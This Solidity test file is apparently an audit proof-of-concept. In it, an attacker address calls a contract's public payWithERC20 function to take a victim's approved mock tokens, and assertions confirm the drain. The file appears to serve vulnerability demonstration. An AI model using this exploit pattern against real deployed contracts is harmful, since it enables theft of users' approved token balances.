// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_256_L07_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xCAFE);
        address attacker = address(0xBEEF);
        _victim(victim);
        _attacker(attacker);
        _measureToken(address(mockToken));

        // Admin setup: enable mockToken as a payment token and set a cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100);

        // Victim holds tokens and approves the protocol (normal setup for agent creation)
        mockToken.mint(victim, 1000);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker abuses the public payWithERC20 to pull the victim's approved tokens
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 1000, "attacker did not gain");
        assertEq(mockToken.balanceOf(victim), 0, "victim did not lose");
    }
}
